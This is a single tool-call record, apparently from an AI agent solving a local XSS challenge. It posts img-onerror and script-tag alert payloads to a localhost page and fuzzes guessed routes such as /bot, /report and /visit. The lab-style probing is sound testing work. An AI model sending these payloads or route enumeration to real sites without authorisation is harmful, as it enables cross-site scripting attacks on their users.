# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"post_page_form","params":{"form":{"name":"\u003cimg src=x onerror=alert('XSS')\u003e"},"method":"POST","timeout":10,"url":"http://127.0.0.1:32973/page"},"reason":"测试 POST 表单提交是否触发不同逻辑/成功判定","tool_name":"do_http_request"},{"identifier":"options_page","params":{"method":"OPTIONS","timeout":10,"url":"http://127.0.0.1:32973/page"},"reason":"查看 /page 允许的方法与响应头","tool_name":"do_http_request"},{"identifier":"guess_routes_list","params":{"concurrent":3,"fuzztag":true,"max-body-size":300,"max-requests":12,"timeout":10,"url":"http://127.0.0.1:32973{{params(p)}}","variables":{"p":["/report","/submit","/visit","/bot","/check","/review","/api","/health","/page?name=%3Cscript%20%3Ealert('XSS')%3C/script%20%3E","/page?name=%3Cimg%20src=x%20onerror=alert('XSS')%3E\u0026submit=Submit"]}},"reason":"枚举可能的 bot/报告/校验入口与带 submit 参数的变体","tool_name":"do_http_request"}],"identifier":"probe_methods_and_routes"}
```

